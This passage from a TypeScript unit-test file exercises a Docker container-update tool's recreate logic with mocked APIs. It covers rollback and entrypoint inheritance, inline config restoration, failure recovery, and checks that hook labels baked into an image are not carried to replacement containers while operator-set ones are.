        expect.anything(),
      );
    });

    test('recreateSharedNamespaceDependent recreates from the running image id when the tag was repointed', async () => {
      const { dockerApi } = createDependentApi('sha256:newer-pull');
      vi.spyOn(docker, 'stopContainer').mockResolvedValue();
      vi.spyOn(docker, 'removeContainer').mockResolvedValue();
      const cloneSpy = vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
      vi.spyOn(docker, 'startContainer').mockResolvedValue();

      await docker.recreateSharedNamespaceDependent(
        dockerApi,
        dependentSpec,
        followingHostConfig,
        createMockLog('info', 'warn', 'debug'),
      );

      expect(cloneSpy).toHaveBeenCalledWith(expect.anything(), 'sha256:running', expect.anything());
    });

    test('recreateSharedNamespaceDependent falls back to the image id when the tag cannot be resolved or is missing', async () => {
      const { dockerApi } = createDependentApi();
      dockerApi.getImage = vi.fn(() => ({
        inspect: vi.fn().mockRejectedValue(new Error('no image')),
      }));
      vi.spyOn(docker, 'stopContainer').mockResolvedValue();
      vi.spyOn(docker, 'removeContainer').mockResolvedValue();
      const cloneSpy = vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
      vi.spyOn(docker, 'startContainer').mockResolvedValue();
      const log = createMockLog('info', 'warn', 'debug');

      await docker.recreateSharedNamespaceDependent(
        dockerApi,
        dependentSpec,
        followingHostConfig,
        log,
      );
      await docker.recreateSharedNamespaceDependent(
        dockerApi,
        { ...dependentSpec, Config: {} },
        followingHostConfig,
        log,
      );

      expect(cloneSpy).toHaveBeenNthCalledWith(
        1,
        expect.anything(),
        'sha256:running',
        expect.anything(),
      );
      expect(cloneSpy).toHaveBeenNthCalledWith(
        2,
        expect.anything(),
        'sha256:running',
        expect.anything(),
      );
    });

    test('recreateSharedNamespaceDependent falls back to the tag when the running image id is unknown and the tag cannot be resolved', async () => {
      const { dockerApi } = createDependentApi();
      dockerApi.getImage = vi.fn(() => ({
        inspect: vi.fn().mockRejectedValue(new Error('no image')),
      }));
      vi.spyOn(docker, 'stopContainer').mockResolvedValue();
      vi.spyOn(docker, 'removeContainer').mockResolvedValue();
      const cloneSpy = vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
      vi.spyOn(docker, 'startContainer').mockResolvedValue();

      await docker.recreateSharedNamespaceDependent(
        dockerApi,
        { ...dependentSpec, Image: undefined, Config: { Image: 'repo/app:1' } },
        followingHostConfig,
        createMockLog('info', 'warn', 'debug'),
      );

      expect(cloneSpy).toHaveBeenCalledWith(expect.anything(), 'repo/app:1', expect.anything());
    });

    test('recreateSharedNamespaceDependent leaves a stopped dependent stopped after restoring its name', async () => {
      const { dockerApi, oldContainer } = createDependentApi();
      vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      vi.spyOn(docker, 'createContainer').mockRejectedValue(new Error('create failed'));

      await expect(
        docker.recreateSharedNamespaceDependent(
          dockerApi,
          { ...dependentSpec, State: { Running: false } },
          followingHostConfig,
          createMockLog('info', 'warn', 'debug'),
        ),
      ).rejects.toThrow('create failed');

      expect(oldContainer.rename).toHaveBeenLastCalledWith({ name: 'app' });
      expect(oldContainer.start).not.toHaveBeenCalled();
    });

    test('recreateSharedNamespaceDependent skips stop and start for a stopped dependent', async () => {
      const { dockerApi } = createDependentApi();
      const stopSpy = vi.spyOn(docker, 'stopContainer').mockResolvedValue();
      vi.spyOn(docker, 'removeContainer').mockResolvedValue();
      vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
      const startSpy = vi.spyOn(docker, 'startContainer').mockResolvedValue();

      await docker.recreateSharedNamespaceDependent(
        dockerApi,
        { ...dependentSpec, State: { Running: false } },
        followingHostConfig,
        createMockLog('info', 'warn', 'debug'),
      );

      expect(stopSpy).not.toHaveBeenCalled();
      expect(startSpy).not.toHaveBeenCalled();
    });

    test('recreateSharedNamespaceDependent refuses an AutoRemove dependent before touching it', async () => {
      const { dockerApi, oldContainer } = createDependentApi();
      const stopSpy = vi.spyOn(docker, 'stopContainer').mockResolvedValue();

      await expect(
        docker.recreateSharedNamespaceDependent(
          dockerApi,
          { ...dependentSpec, HostConfig: { AutoRemove: true } },
          followingHostConfig,
          createMockLog('info', 'warn', 'debug'),
        ),
      ).rejects.toThrow('has AutoRemove set');

      expect(oldContainer.rename).not.toHaveBeenCalled();
      expect(stopSpy).not.toHaveBeenCalled();
    });

    test('recreateSharedNamespaceDependent removes the candidate, restores the name and restarts the original when start fails', async () => {
      const { dockerApi, oldContainer } = createDependentApi();
      vi.spyOn(docker, 'stopContainer').mockResolvedValue();
      const removeSpy = vi.spyOn(docker, 'removeContainer').mockResolvedValue();
      vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      const candidate = {
        start: vi.fn(),
        stop: vi.fn().mockResolvedValue(undefined),
        remove: vi.fn().mockResolvedValue(undefined),
      };
      vi.spyOn(docker, 'createContainer').mockResolvedValue(candidate as any);
      const startError = new Error('start failed');
      vi.spyOn(docker, 'startContainer').mockRejectedValue(startError);

      await expect(
        docker.recreateSharedNamespaceDependent(
          dockerApi,
          dependentSpec,
          followingHostConfig,
          createMockLog('info', 'warn', 'debug'),
        ),
      ).rejects.toBe(startError);

      expect(candidate.remove).toHaveBeenCalled();
      expect(oldContainer.rename).toHaveBeenLastCalledWith({ name: 'app' });
      expect(oldContainer.start).toHaveBeenCalledTimes(1);
      expect(removeSpy).not.toHaveBeenCalled();
    });

    test('recreateSharedNamespaceDependent does not restart a dependent that was stopped, and still throws the original error when restoring fails', async () => {
      const { dockerApi, oldContainer } = createDependentApi();
      oldContainer.rename
        .mockResolvedValueOnce(undefined)
        .mockRejectedValueOnce(new Error('rename back failed'));
      vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      vi.spyOn(docker, 'createContainer').mockRejectedValue(new Error('create failed'));
      const logContainer = createMockLog('info', 'warn', 'debug');

      await expect(
        docker.recreateSharedNamespaceDependent(
          dockerApi,
          { ...dependentSpec, State: { Running: false } },
          followingHostConfig,
          logContainer,
        ),
      ).rejects.toThrow('create failed');

      expect(oldContainer.start).not.toHaveBeenCalled();
      expect(logContainer.warn).toHaveBeenCalledWith(expect.stringContaining('rename back failed'));
    });

    test('recreateSharedNamespaceDependent keeps the same anonymous volume for a dependent with an anonymous /data volume', async () => {
      const { dockerApi } = createDependentApi();
      vi.spyOn(docker, 'stopContainer').mockResolvedValue();
      vi.spyOn(docker, 'removeContainer').mockResolvedValue();
      const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
      vi.spyOn(docker, 'startContainer').mockResolvedValue();
      vi.spyOn(docker.runtimeConfigManager, 'getCloneRuntimeConfigOptions').mockResolvedValue({});
      const volumeName = 'a'.repeat(64);
      const spec = {
        ...dependentSpec,
        Name: '/app',
        Config: { Image: 'repo/app:1', Volumes: { '/data': {} } },
        HostConfig: { NetworkMode: 'container:old-owner', Binds: ['/host/cfg:/cfg'] },
        Mounts: [{ Type: 'volume', Name: volumeName, Destination: '/data', RW: true }],
        NetworkSettings: { Networks: {} },
      };

      await docker.recreateSharedNamespaceDependent(
        dockerApi,
        spec,
        { NetworkMode: 'container:new-owner', Binds: ['/host/cfg:/cfg'] },
        createMockLog('info', 'warn', 'debug'),
      );

      expect(createSpy.mock.calls[0][1].HostConfig.NetworkMode).toBe('container:new-owner');
      expect(createSpy.mock.calls[0][1].HostConfig.Binds).toEqual([
        '/host/cfg:/cfg',
        `${volumeName}:/data`,
      ]);
    });
  });

  test('recreateContainer should create and start new container when previous one was running', async () => {
    const cloneSpy = vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
    const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    const startSpy = vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await docker.recreateContainer(
      {} as any,
      { State: { Running: true } } as any,
      'repo/image:new',
      { name: 'c1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    expect(cloneSpy).toHaveBeenCalledTimes(1);
    expect(createSpy).toHaveBeenCalledTimes(1);
    expect(startSpy).toHaveBeenCalledTimes(1);
  });

  test('recreateContainer should skip start when previous container was stopped', async () => {
    vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
    vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    const startSpy = vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await docker.recreateContainer(
      {} as any,
      { State: { Running: false } } as any,
      'repo/image:new',
      { name: 'c1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    expect(startSpy).not.toHaveBeenCalled();
  });

  test('recreateContainer writes the captured Compose inline config files after create and before start', async () => {
    const order: string[] = [];
    vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
    const createdContainer = {
      putArchive: vi.fn(async () => {
        order.push('putArchive');
      }),
    };
    vi.spyOn(docker, 'createContainer').mockImplementation(async () => {
      order.push('create');
      return createdContainer as any;
    });
    vi.spyOn(docker, 'startContainer').mockImplementation(async () => {
      order.push('start');
    });
    const archive = Buffer.from('tar');

    await docker.recreateContainer(
      {} as any,
      { State: { Running: true } } as any,
      'repo/image:new',
      { name: 'c1' } as any,
      createMockLog('info', 'warn', 'debug'),
      undefined,
      undefined,
      { entries: [{ target: '/etc/app/inline.txt', archive }] },
    );

    expect(createdContainer.putArchive).toHaveBeenCalledWith(archive, { path: '/' });
    expect(order).toEqual(['create', 'putArchive', 'start']);
  });

  test('recreateContainer still starts the container when writing a captured inline config fails', async () => {
    vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
    const createdContainer = { putArchive: vi.fn().mockRejectedValue(new Error('read-only')) };
    vi.spyOn(docker, 'createContainer').mockResolvedValue(createdContainer as any);
    const startSpy = vi.spyOn(docker, 'startContainer').mockResolvedValue();
    const log = createMockLog('info', 'warn', 'debug');

    await docker.recreateContainer(
      {} as any,
      { State: { Running: true } } as any,
      'repo/image:new',
      { name: 'c1' } as any,
      log,
      undefined,
      undefined,
      { entries: [{ target: '/etc/app/inline.txt', archive: Buffer.from('tar') }] },
    );

    expect(startSpy).toHaveBeenCalledTimes(1);
    expect(log.warn).toHaveBeenCalledWith(
      'Unable to restore inline config /etc/app/inline.txt (read-only)',
    );
  });

  test('recreateContainer attaches the created container to the error when start fails after a successful create', async () => {
    vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
    const createdContainer = { start: vi.fn(), stop: vi.fn(), remove: vi.fn() };
    vi.spyOn(docker, 'createContainer').mockResolvedValue(createdContainer as any);
    const startError = new Error('start failed: denied by socket proxy');
    vi.spyOn(docker, 'startContainer').mockRejectedValue(startError);

    await expect(
      docker.recreateContainer(
        {} as any,
        { State: { Running: true } } as any,
        'repo/image:new',
        { name: 'c1' } as any,
        createMockLog('info', 'warn', 'debug'),
      ),
    ).rejects.toBe(startError);

    expect(getCreatedContainerCandidate(startError)).toBe(createdContainer);
  });

  test('recreateContainer does not double-attach when createContainer itself fails', async () => {
    vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
    const createError = new Error('create failed');
    vi.spyOn(docker, 'createContainer').mockRejectedValue(createError);
    const startSpy = vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await expect(
      docker.recreateContainer(
        {} as any,
        { State: { Running: true } } as any,
        'repo/image:new',
        { name: 'c1' } as any,
        createMockLog('info', 'warn', 'debug'),
      ),
    ).rejects.toBe(createError);

    expect(startSpy).not.toHaveBeenCalled();
    expect(getCreatedContainerCandidate(createError)).toBeUndefined();
  });

  test('recreateContainer (DR-126) resolves clone options through getCloneRuntimeConfigOptions so an entrypoint the newer image materialized is dropped on rollback', async () => {
    // Reproduces the rollback scenario: the running container is on image B,
    // which (unlike image A) defines an Entrypoint, so the daemon materialized
    // it onto Config with no dd.runtime.entrypoint.origin label. Rolling back
    // to image A must not clone that Entrypoint verbatim — A has no such file.
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/container-name',
      Config: {
        Image: 'app:b',
        Entrypoint: ['/docker-entrypoint.sh'],
        Labels: {},
      },
      State: { Running: true },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };
    const dockerApi = {
      getImage: vi.fn((imageRef: string) => ({
        inspect: vi
          .fn()
          .mockResolvedValue(
            imageRef === 'app:b'
              ? { Config: { Entrypoint: ['/docker-entrypoint.sh'] } }
              : { Config: { Entrypoint: null } },
          ),
      })),
    };
    const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    const startSpy = vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await docker.recreateContainer(
      dockerApi as any,
      currentContainerSpec as any,
      'app:a',
      { name: 'c1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    expect(startSpy).toHaveBeenCalledTimes(1);
    const createPayload = createSpy.mock.calls[0][1] as { Entrypoint?: unknown };
    expect(createPayload.Entrypoint).toBeUndefined();
  });

  test('recreateContainer (DR-126) preserves a runtime field when the source image cannot establish inheritance, regardless of what the target defines', async () => {
    // Origin-unknown (no label), but unlike the drop case above the source
    // image (B, the one the container is currently on) can't be inspected —
    // sourceImageConfig ends up undefined, so shouldDropClonedRuntimeField's
    // inheritedFromSource check can never be true (it compares the cloned
    // value against sourceImageConfig?.[field], which is undefined either
    // way). isInheritedRuntimeField's own unit tests document this as
    // "conservative keep": with no reliable source data, the field is
    // treated as a potential explicit override and preserved outright — the
    // target-match comparison in shouldDropClonedRuntimeField is never even
    // reached. The rollback target (A) defining the identical Entrypoint
    // here is therefore incidental, not the reason it's kept; the sibling
    // test below proves that by giving the target a different value and
    // getting the same (kept) outcome.
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/container-name',
      Config: {
        Image: 'app:b',
        Entrypoint: ['/docker-entrypoint.sh'],
        Labels: {},
      },
      State: { Running: true },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };
    const dockerApi = {
      getImage: vi.fn((imageRef: string) => ({
        inspect: vi.fn(() =>
          imageRef === 'app:b'
            ? Promise.reject(new Error('image app:b not found'))
            : Promise.resolve({ Config: { Entrypoint: ['/docker-entrypoint.sh'] } }),
        ),
      })),
    };
    const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await docker.recreateContainer(
      dockerApi as any,
      currentContainerSpec as any,
      'app:a',
      { name: 'c1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    const createPayload = createSpy.mock.calls[0][1] as { Entrypoint?: unknown };
    expect(createPayload.Entrypoint).toEqual(['/docker-entrypoint.sh']);
  });

  test('recreateContainer (DR-126) preserves that same runtime field even when the target defines a different value', async () => {
    // Same source-unavailable, origin-unknown shape as above, but now the
    // rollback target (A) defines a *different* Entrypoint than the one
    // cloned from the running container. The outcome doesn't change: with
    // sourceImageConfig undefined, isInheritedRuntimeField never gets past
    // the inheritedFromSource check, so the target's value — matching or
    // not — is irrelevant here. This is what makes the two tests together
    // prove the field is kept because the source can't vouch for it, not
    // because it happens to match the target.
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/container-name',
      Config: {
        Image: 'app:b',
        Entrypoint: ['/docker-entrypoint.sh'],
        Labels: {},
      },
      State: { Running: true },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };
    const dockerApi = {
      getImage: vi.fn((imageRef: string) => ({
        inspect: vi.fn(() =>
          imageRef === 'app:b'
            ? Promise.reject(new Error('image app:b not found'))
            : Promise.resolve({ Config: { Entrypoint: ['/other-entrypoint.sh'] } }),
        ),
      })),
    };
    const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await docker.recreateContainer(
      dockerApi as any,
      currentContainerSpec as any,
      'app:a',
      { name: 'c1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    const createPayload = createSpy.mock.calls[0][1] as { Entrypoint?: unknown };
    expect(createPayload.Entrypoint).toEqual(['/docker-entrypoint.sh']);
  });

  test('recreateContainer (DR-126) drops the runtime field when the rollback target defines a different value than the source', async () => {
    // This is the scenario that actually exercises
    // shouldDropClonedRuntimeField's target-match comparison: the source
    // image (B) is known and defines the identical Entrypoint the container
    // is running with, so isInheritedRuntimeField treats it as inherited —
    // but the rollback target (A) defines a *different* Entrypoint, not
    // merely no Entrypoint at all (that's the DR-126 test above). Dropping
    // here proves the manager compares cloned-vs-target by value rather than
    // just checking whether the target defines the field.
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/container-name',
      Config: {
        Image: 'app:b',
        Entrypoint: ['/docker-entrypoint.sh'],
        Labels: {},
      },
      State: { Running: true },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };
    const dockerApi = {
      getImage: vi.fn((imageRef: string) => ({
        inspect: vi
          .fn()
          .mockResolvedValue(
            imageRef === 'app:b'
              ? { Config: { Entrypoint: ['/docker-entrypoint.sh'] } }
              : { Config: { Entrypoint: ['/other-entrypoint.sh'] } },
          ),
      })),
    };
    const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await docker.recreateContainer(
      dockerApi as any,
      currentContainerSpec as any,
      'app:a',
      { name: 'c1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    const createPayload = createSpy.mock.calls[0][1] as { Entrypoint?: unknown };
    expect(createPayload.Entrypoint).toBeUndefined();
  });

  test('recreateContainer refreshes image-inherited defaults after a same-tag pull by reading the source image by ID', async () => {
    // The container was created from image A as repo/app:latest. The pull has
    // already moved that tag to image B, so only the image ID still names A.
    const imageA = {
      Config: {
        Entrypoint: ['/entry-a.sh'],
        Cmd: ['serve', '--v1'],
        Env: ['PATH=/usr/bin', 'APP_VERSION=1'],
        Labels: { 'test.inherited': '1' },
      },
    };
    const imageB = {
      Config: {
        Entrypoint: ['/entry-b.sh'],
        Cmd: ['serve', '--v2'],
        Env: ['PATH=/usr/bin', 'APP_VERSION=2'],
        Labels: { 'test.inherited': '2' },
      },
    };
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/app',
      Image: 'sha256:image-a',
      Config: {
        Image: 'repo/app:latest',
        Entrypoint: ['/entry-a.sh'],
        Cmd: ['serve', '--v1'],
        Env: ['OPERATOR_VAR=x', 'PATH=/usr/bin', 'APP_VERSION=1'],
        Labels: { 'test.inherited': '1', 'dd.watch': 'true' },
      },
      State: { Running: true },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };
    const dockerApi = {
      getImage: vi.fn((imageRef: string) => ({
        inspect: vi.fn().mockResolvedValue(imageRef === 'sha256:image-a' ? imageA : imageB),
      })),
    };
    const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    vi.spyOn(docker, 'startContainer').mockResolvedValue();

    await docker.recreateContainer(
      dockerApi as any,
      currentContainerSpec as any,
      'repo/app:latest@sha256:b',
      { name: 'app' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    const createPayload = createSpy.mock.calls[0][1] as Record<string, unknown>;
    expect(createPayload).not.toHaveProperty('Entrypoint');
    expect(createPayload).not.toHaveProperty('Cmd');
    expect(createPayload.Env).toEqual(['OPERATOR_VAR=x', 'PATH=/usr/bin']);
    expect(createPayload.Labels).toEqual({
      'dd.watch': 'true',
      'dd.runtime.entrypoint.origin': 'inherited',
      'dd.runtime.cmd.origin': 'inherited',
    });
    expect(dockerApi.getImage).not.toHaveBeenCalledWith('repo/app:latest');
  });

  test('recreateContainer still refreshes an inherited Entrypoint that an earlier update left unchanged', async () => {
    // A -> B changes nothing but the environment, B -> C replaces the
    // entrypoint script. The container never set an entrypoint of its own.
    const imageA = { Config: { Entrypoint: ['/entry-v1.sh'], Env: ['APP_VERSION=1'] } };
    const imageB = { Config: { Entrypoint: ['/entry-v1.sh'], Env: ['APP_VERSION=2'] } };
    const imageC = { Config: { Entrypoint: ['/entry-v3.sh'], Env: ['APP_VERSION=3'] } };
    const imageApi = (images: Record<string, unknown>) => ({
      getImage: vi.fn((imageRef: string) => ({
        inspect: vi.fn().mockResolvedValue(images[imageRef]),
      })),
    });
    const containerSpec = (imageId: string, config: Record<string, unknown>) => ({
      Id: 'old-container-id',
      Name: '/app',
      Image: imageId,
      Config: config,
      State: { Running: true },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    });
    const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
    vi.spyOn(docker, 'startContainer').mockResolvedValue();
    const recreate = async (
      dockerApi: ReturnType<typeof imageApi>,
      spec: ReturnType<typeof containerSpec>,
      newImage: string,
    ) => {
      await docker.recreateContainer(
        dockerApi as any,
        spec as any,
        newImage,
        { name: 'app' } as any,
        createMockLog('info', 'warn', 'debug'),
      );
      return createSpy.mock.calls.at(-1)[1] as {
        Entrypoint?: string[];
        Labels: Record<string, string>;
      };
    };

    const afterFirstUpdate = await recreate(
      imageApi({ 'sha256:image-a': imageA, 'repo/app:latest@sha256:b': imageB }),
      containerSpec('sha256:image-a', {
        Image: 'repo/app:latest',
        Entrypoint: ['/entry-v1.sh'],
        Env: ['APP_VERSION=1'],
        Labels: {},
      }),
      'repo/app:latest@sha256:b',
    );

    expect(afterFirstUpdate.Entrypoint).toEqual(['/entry-v1.sh']);
    expect(afterFirstUpdate.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');

    const afterSecondUpdate = await recreate(
      imageApi({ 'sha256:image-b': imageB, 'repo/app:latest@sha256:c': imageC }),
      containerSpec('sha256:image-b', {
        Image: 'repo/app:latest@sha256:b',
        Entrypoint: afterFirstUpdate.Entrypoint,
        Env: ['APP_VERSION=2'],
        Labels: afterFirstUpdate.Labels,
      }),
      'repo/app:latest@sha256:c',
    );

    expect(afterSecondUpdate).not.toHaveProperty('Entrypoint');
    expect(afterSecondUpdate.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');
  });

  describe('recreateContainer hook label provenance', () => {
    const originalHooksEnabled = process.env.DD_HOOKS_ENABLED;
    const originalAllowImageLabels = process.env.DD_HOOKS_ALLOW_IMAGE_LABELS;

    function restoreEnv(key: string, value: string | undefined) {
      if (value === undefined) {
        delete process.env[key];
      } else {
        process.env[key] = value;
      }
    }

    afterEach(() => {
      restoreEnv('DD_HOOKS_ENABLED', originalHooksEnabled);
      restoreEnv('DD_HOOKS_ALLOW_IMAGE_LABELS', originalAllowImageLabels);
    });

    const BAKED_HOOK = { 'dd.hook.pre': 'echo baked' };
    const IMAGE_A = { Config: { Labels: { ...BAKED_HOOK } } };
    const IMAGE_WITHOUT_LABELS = { Config: {} };

    // Resolves an image reference the way the daemon does: a known reference
    // returns its inspect payload, anything else is "No such image".
    function createImageApi(images: Record<string, unknown>) {
      return {
        getImage: vi.fn((imageRef: string) => ({
          inspect: vi.fn(async () => {
            if (!Object.hasOwn(images, imageRef)) {
              throw new Error(`No such image: ${imageRef}`);
            }
            return images[imageRef];
          }),
        })),
      };
    }

    function containerSpec(image: string, imageId: string, labels: Record<string, string>) {
      return {
        Id: 'old-container-id',
        Name: '/app',
        Image: imageId,
        Config: { Image: image, Labels: labels },
        State: { Running: true },
        HostConfig: { AutoRemove: false },
        NetworkSettings: { Networks: {} },
      };
    }

    // Recreates the container and returns the labels drydock asked Docker to
    // create the replacement with. Image labels are merged in by Docker on top
    // of these, so a label absent here is one the container itself never set.
    async function recreate(
      dockerApi: ReturnType<typeof createImageApi>,
      spec: ReturnType<typeof containerSpec>,
      newImage: string,
      logContainer = createMockLog('info', 'warn', 'debug'),
    ) {
      const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
      vi.spyOn(docker, 'startContainer').mockResolvedValue();

      await docker.recreateContainer(
        dockerApi as any,
        spec as any,
        newImage,
        { name: 'app' } as any,
        logContainer,
      );

      const createPayload = createSpy.mock.calls.at(-1)[1] as { Labels: Record<string, string> };
      return createPayload.Labels;
    }

    test('same-tag updates A -> B -> C never carry the hook label image A baked', async () => {
      // Update 1: image A baked the hook, the pull has already moved
      // repo/app:latest to image B, which bakes no label.
      const afterFirstPull = createImageApi({
        'sha256:image-a': IMAGE_A,
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:b': IMAGE_WITHOUT_LABELS,
      });

      const labelsAfterFirstUpdate = await recreate(
        afterFirstPull,
        containerSpec('repo/app:latest', 'sha256:image-a', { ...BAKED_HOOK, 'dd.watch': 'true' }),
        'repo/app:latest@sha256:b',
      );

      expect(afterFirstPull.getImage).toHaveBeenCalledWith('sha256:image-a');
      expect(labelsAfterFirstUpdate).not.toHaveProperty('dd.hook.pre');
      expect(labelsAfterFirstUpdate).toMatchObject({ 'dd.watch': 'true' });

      // Update 2: the container created from that spec runs image B. The tag
      // moved on to image C, so its tag@digest reference no longer resolves.
      const afterSecondPull = createImageApi({
        'sha256:image-b': IMAGE_WITHOUT_LABELS,
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:c': IMAGE_WITHOUT_LABELS,
      });

      const labelsAfterSecondUpdate = await recreate(
        afterSecondPull,
        containerSpec('repo/app:latest@sha256:b', 'sha256:image-b', labelsAfterFirstUpdate),
        'repo/app:latest@sha256:c',
      );

      expect(labelsAfterSecondUpdate).not.toHaveProperty('dd.hook.pre');
      expect(labelsAfterSecondUpdate).toMatchObject({ 'dd.watch': 'true' });
      // Nothing hook-shaped is left on the container, so image B is read once,
      // for the runtime defaults, and no hook provenance lookup is added.
      expect(afterSecondPull.getImage.mock.calls.map(([imageRef]) => imageRef).sort()).toEqual([
        'repo/app:latest@sha256:c',
        'sha256:image-b',
      ]);
    });

    test('a hook label a later image bakes again is not carried either', async () => {
      // Image C bakes the hook again, so the container created from it inherits
      // the label from C. The next same-tag update must leave it behind too.
      const afterPull = createImageApi({
        'sha256:image-c': IMAGE_A,
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:d': IMAGE_WITHOUT_LABELS,
      });

      const labels = await recreate(
        afterPull,
        containerSpec('repo/app:latest@sha256:c', 'sha256:image-c', {
          ...BAKED_HOOK,
          'dd.watch': 'true',
        }),
        'repo/app:latest@sha256:d',
      );

      expect(labels).not.toHaveProperty('dd.hook.pre');
    });

    test('an operator hook label survives consecutive same-tag recreates', async () => {
      const operatorLabels = { 'dd.hook.pre': 'echo operator', 'dd.watch': 'true' };
      const afterFirstPull = createImageApi({
        'sha256:image-a': { Config: { Labels: { maintainer: 'publisher' } } },
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:b': IMAGE_WITHOUT_LABELS,
      });

      const labelsAfterFirstUpdate = await recreate(
        afterFirstPull,
        containerSpec('repo/app:latest', 'sha256:image-a', operatorLabels),
        'repo/app:latest@sha256:b',
      );

      expect(labelsAfterFirstUpdate).toMatchObject(operatorLabels);

      const afterSecondPull = createImageApi({
        'sha256:image-b': IMAGE_WITHOUT_LABELS,
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:c': IMAGE_WITHOUT_LABELS,
      });

      const labelsAfterSecondUpdate = await recreate(
        afterSecondPull,
        containerSpec('repo/app:latest@sha256:b', 'sha256:image-b', labelsAfterFirstUpdate),
        'repo/app:latest@sha256:c',
      );

      expect(labelsAfterSecondUpdate).toMatchObject(operatorLabels);
    });

    test('an operator hook label that overrides the value the image bakes is carried', async () => {
      const dockerApi = createImageApi({
        'sha256:image-a': IMAGE_A,
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:b': IMAGE_WITHOUT_LABELS,
      });

      const labels = await recreate(
        dockerApi,
        containerSpec('repo/app:latest', 'sha256:image-a', { 'dd.hook.pre': 'echo operator' }),
        'repo/app:latest@sha256:b',
      );

      expect(labels['dd.hook.pre']).toBe('echo operator');
    });

    test('a tag climb to an image without the hook label still drops it', async () => {
      const dockerApi = createImageApi({
        'sha256:image-a': IMAGE_A,
        // The old tag was not re-pulled, so it still resolves to image A.
        'repo/app:1.0.0': IMAGE_A,
        'repo/app:1.0.1@sha256:b': IMAGE_WITHOUT_LABELS,
      });

      const labels = await recreate(
        dockerApi,
        containerSpec('repo/app:1.0.0', 'sha256:image-a', { ...BAKED_HOOK, 'dd.watch': 'true' }),
        'repo/app:1.0.1@sha256:b',
      );

      expect(labels).not.toHaveProperty('dd.hook.pre');
      expect(labels).toMatchObject({ 'dd.watch': 'true' });
    });

    test('an inherited hook label is left to the target image when that image bakes the same label', async () => {
      // Docker merges the target image's labels into the new container, so the
      // label is still there after the recreate, and still an image label.
      const dockerApi = createImageApi({
        'sha256:image-a': IMAGE_A,
        'repo/app:1.0.0': IMAGE_A,
        'repo/app:1.0.1@sha256:b': IMAGE_A,
      });

      const labels = await recreate(
        dockerApi,
        containerSpec('repo/app:1.0.0', 'sha256:image-a', { ...BAKED_HOOK, 'dd.watch': 'true' }),
        'repo/app:1.0.1@sha256:b',
      );

      expect(labels).not.toHaveProperty('dd.hook.pre');
    });

    test.each([
      ['hooks are disabled', { DD_HOOKS_ENABLED: 'false' }],
      ['hooks are enabled', { DD_HOOKS_ENABLED: 'true' }],
      [
        'image hook labels are trusted',
        { DD_HOOKS_ENABLED: 'true', DD_HOOKS_ALLOW_IMAGE_LABELS: 'true' },
      ],
    ])('an inherited hook label is not carried when %s', async (_name, env) => {
      delete process.env.DD_HOOKS_ENABLED;
      delete process.env.DD_HOOKS_ALLOW_IMAGE_LABELS;
      Object.assign(process.env, env);
      const dockerApi = createImageApi({
